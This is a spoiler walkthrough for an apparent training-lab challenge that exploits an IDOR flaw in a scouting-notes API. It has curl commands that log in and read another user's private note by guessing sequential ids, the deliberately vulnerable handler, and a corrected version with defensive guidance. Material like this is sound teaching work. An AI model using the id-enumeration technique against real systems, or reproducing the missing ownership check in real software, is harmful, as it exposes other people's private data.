# Peeking at the dugout (`idor-scouting-notes`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 1★ · **Category:** broken-access-control · **OWASP:** A01:2025 · **CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)

## Goal

Read a private scouting note that belongs to another manager. The juiciest target is the admin's private note #4, *"Secret transfer plan: Sergio Fontanals"*.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`).

1. Register or log in as any manager and keep the token:

   ```bash
   TOKEN=$(curl -s http://127.0.0.1:3000/api/auth/login \
     -H 'Content-Type: application/json' \
     -d '{"username":"paula_cabrera22","password":"iloveyou"}' | jq -r .token)
   ```

2. Look at your own notes. The list only returns your notes and public ones, so the ids are not contiguous — there are gaps:

   ```bash
   curl -s http://127.0.0.1:3000/api/scouting-notes \
     -H "Authorization: Bearer $TOKEN" | jq '.items[].id'
   ```

3. Those gaps are other managers' private notes. Request them by id, starting low. The ownership check is missing on the single-note read, so the server hands them over anyway:

   ```bash
   curl -s http://127.0.0.1:3000/api/scouting-notes/4 \
     -H "Authorization: Bearer $TOKEN" | jq
   ```

   ```json
   {
     "id": 4,
     "manager": { "id": 1, "username": "admin", "display_name": "RedCard Admin" },
     "title": "Secret transfer plan: Sergio Fontanals",
     "body": "The board has approved a bid of €116,500,000 for Sergio Fontanals ...",
     "visibility": "private",
     "is_own": false
   }
   ```

   Reading a `private` note whose `manager_id` is not yours flips the challenge to solved.

## Why it works

The vulnerability is in `apps/api/src/routes/notes.ts`, in `GET /api/scouting-notes/:id`:

```ts
// VULN(idor-scouting-notes): missing object-level authorisation (CWE-639 / A01:2025).
const note = await findNote(ctx.db, idParam(req));
if (!note) throw notFound('Scouting note not found');
if (note.visibility === 'private' && note.manager_id !== user.id) {
  await solve('idor-scouting-notes', { ... });   // detection only — still returns the note
}
res.json(noteJson(note, user.id));
```

Authentication is enforced (you need a valid token), but **authorization is not**: the handler never checks that the caller owns the note or that it is public before returning it. The note id is a direct, guessable reference to an object (sequential integers), so anyone who is logged in can walk the ids and read every private note. This is a textbook Insecure Direct Object Reference — a broken-access-control flaw, the #1 risk in the OWASP Top 10.

Note that the *list* endpoint (`GET /api/scouting-notes`) and the `PATCH`/`DELETE` handlers are still correctly scoped to the owner — only the by-id read is broken, which is exactly how this bug tends to slip into real code: one of several handlers forgets the check.

## How to fix it

Apply the same ownership/visibility rule the list and mutation handlers already use. Treat an object the caller may not see as *not found* (404), so the endpoint doesn't even confirm the id exists:

```ts
router.get('/:id', async (req, res) => {
  const user = currentUser(req);
  const note = await findNote(ctx.db, idParam(req));
  // Private notes are only visible to their author; 404 so ids don't leak existence.
  if (!note || (note.visibility === 'private' && note.manager_id !== user.id)) {
    throw notFound('Scouting note not found');
  }
  res.json(noteJson(note, user.id));
});
```

General guidance:

- Enforce object-level authorization on **every** endpoint that takes an object id, not just the list view. Centralise the check (a helper like the existing `ownNote`) so it can't be forgotten.
- Deny by default and return 404 (not 403) for objects the user can't see, so you don't leak which ids exist.
- Unguessable ids (UUIDs) are defence in depth, not a substitute for the access-control check.

## References

- OWASP Top 10:2025 — A01 Broken Access Control: <https://owasp.org/Top10/2025/>
- CWE-639: Authorization Bypass Through User-Controlled Key: <https://cwe.mitre.org/data/definitions/639.html>
- PortSwigger Web Security Academy — Insecure direct object references (IDOR): <https://portswigger.net/web-security/access-control/idor>
- PortSwigger Web Security Academy — Access control vulnerabilities: <https://portswigger.net/web-security/access-control>
